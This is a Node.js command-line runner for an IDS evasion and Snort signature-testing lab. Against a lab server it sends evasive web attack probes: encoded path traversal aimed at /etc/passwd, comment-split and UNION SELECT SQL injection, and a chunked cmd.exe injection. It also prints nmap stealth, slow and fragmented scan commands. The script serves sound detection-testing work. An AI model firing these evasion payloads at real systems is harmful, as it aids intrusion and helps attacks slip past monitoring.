#!/usr/bin/env node
/**
 * IDS/IPS Evasion & Snort Signature Detection Lab — Zero-Dependency CLI Runner
 *
 * Replaces legacy Python/Scapy scripts with a Node.js 22+ CLI for:
 *   1. Evaluating the full 98-cell matrix + chained attacks against the Workbench API:
 *        node scripts/live-lab-runner.mjs --workbench http://localhost:3000
 *   2. Dispatching baseline & evasive HTTP probes against a Docker/VM victim server
 *      monitored by Snort 3:
 *        node scripts/live-lab-runner.mjs --target http://localhost:8080
 */

import http from "node:http";
import { URL } from "node:url";

function parseArgs(argv) {
  const args = { workbench: null, target: null, help: false };
  for (let i = 0; i < argv.length; i++) {
    const token = argv[i];
    if (token === "--workbench" && argv[i + 1]) {
      args.workbench = argv[++i].replace(/\/$/, "");
    } else if (token === "--target" && argv[i + 1]) {
      args.target = argv[++i].replace(/\/$/, "");
    } else if (token === "-h" || token === "--help") {
      args.help = true;
    }
  }
  return args;
}

function sendRawHttpProbe(targetUrl, method, rawPath, headers = {}, body = "") {
  return new Promise((resolve, reject) => {
    const parsed = new URL(targetUrl);
    const req = http.request(
      {
        hostname: parsed.hostname,
        port: parsed.port || 80,
        path: rawPath,
        method,
        headers,
        timeout: 4000,
      },
      (res) => {
        res.resume();
        res.on("end", () => resolve({ status: res.statusCode ?? 0 }));
      }
    );
    req.on("error", reject);
    req.on("timeout", () => {
      req.destroy(new Error("Request timed out"));
    });
    if (body) req.write(body);
    req.end();
  });
}

async function runWorkbenchAudit(baseUrl) {
  console.log(`\n[Workbench Audit] Target: ${baseUrl}\n`);
  const healthRes = await fetch(`${baseUrl}/api/health`);
  if (!healthRes.ok) {
    throw new Error(`GET /api/health failed with HTTP ${healthRes.status}`);
  }
  const health = await healthRes.json();
  console.log(`Health Status         : ${health.status} (${health.rules} active rules)`);

  const matrixRes = await fetch(`${baseUrl}/api/matrix`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({}),
  });
  if (!matrixRes.ok) {
    throw new Error(`POST /api/matrix failed with HTTP ${matrixRes.status}`);
  }
  const report = await matrixRes.json();
  const s = report.summary;

  console.log(`Total Matrix Cells    : ${s.total_tests}`);
  console.log(`Naive Bypasses        : ${s.naive_bypasses} (${s.naive_bypass_rate}%)`);
  console.log(`Tuned Catch Rate      : ${s.tuned_detections}/${s.total_tests} (${s.tuned_remediation_rate}%)`);
  console.log(`Active Blind Spots    : ${s.blind_spots}`);
  console.log(`Benign False Positives: ${s.false_positives}/${s.benign_total} (${s.false_positive_rate}%)`);

  const chainRes = await fetch(`${baseUrl}/api/test`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      payload: "' UNION SELECT username, password FROM users-- -",
      techniques: ["inline_comment", "double_url_encode", "chunked_transfer"],
      protocol: "http",
      record_log: false,
    }),
  });
  const chain = await chainRes.json();
  console.log(`\n[3-Layer Chained SQLi Check]`);
  console.log(`  Verdict    : ${chain.verdict}`);
  console.log(`  Passes     : ${chain.preprocessor_passes}`);
  console.log(`  Normalized : ${chain.normalized_payload}`);
}

async function runLiveTargetProbes(targetUrl) {
  console.log(`\n[Live Snort Sensor Probes] Target: ${targetUrl}`);
  console.log("Only run against authorized lab containers/VMs (e.g. docker compose up).\n");

  const probes = [
    {
      label: "Baseline LFI (/etc/passwd)",
      method: "GET",
      path: "/?file=/etc/passwd",
    },
    {
      label: "URL-Encoded LFI (%2Fetc%2Fpasswd)",
      method: "GET",
      path: "/?file=%2Fetc%2Fpasswd",
    },
    {
      label: "Double URL-Encoded LFI (%252Fetc%252Fpasswd)",
      method: "GET",
      path: "/?file=%252Fetc%252Fpasswd",
    },
    {
      label: "Dot-Segment Traversal (/./etc/tmp/../passwd)",
      method: "GET",
      path: "/?file=/./etc/tmp/../passwd",
    },
    {
      label: "Inline Comment SQLi (UN/**/ION SE/**/LECT)",
      method: "GET",
      path: "/?q=UN/**/ION%20SE/**/LECT%201,2",
    },
    {
      label: "Chunked Body Command Injection (cmd.exe)",
      method: "POST",
      path: "/upload",
      headers: { "Transfer-Encoding": "chunked", "Content-Type": "text/plain" },
      body: "3\r\ncmd\r\n4\r\n.exe\r\n0\r\n\r\n",
    },
  ];

  for (const probe of probes) {
    try {
      const res = await sendRawHttpProbe(
        targetUrl,
        probe.method,
        probe.path,
        probe.headers,
        probe.body
      );
      console.log(`  [SENT -> HTTP ${res.status}] ${probe.label}`);
    } catch (err) {
      const msg = err instanceof Error ? err.message : String(err);
      console.log(`  [ERROR] ${probe.label}: ${msg}`);
    }
  }

  console.log("\nFor L3/L4 tests against a lab VM/container IP <TARGET_IP>, run:");
  console.log("  Oversized ICMP : ping -c 4 -s 120 <TARGET_IP>");
  console.log("  TCP SYN Scan   : sudo nmap -sS -T4 -p 1-100 <TARGET_IP>");
  console.log("  Low-and-Slow   : sudo nmap -sS -T1 -p 22,80,443,8080 <TARGET_IP>");
  console.log("  IP Fragments   : sudo nmap -f -sS -p 80 <TARGET_IP>\n");
}

async function main() {
  const args = parseArgs(process.argv.slice(2));
  if (args.help || (!args.workbench && !args.target)) {
    console.log("Usage:");
    console.log("  node scripts/live-lab-runner.mjs --workbench http://localhost:3000");
    console.log("  node scripts/live-lab-runner.mjs --target http://localhost:8080");
    process.exit(args.help ? 0 : 1);
  }
  if (args.workbench) {
    await runWorkbenchAudit(args.workbench);
  }
  if (args.target) {
    await runLiveTargetProbes(args.target);
  }
}

main().catch((err) => {
  console.error("Runner error:", err instanceof Error ? err.message : err);
  process.exit(1);
});
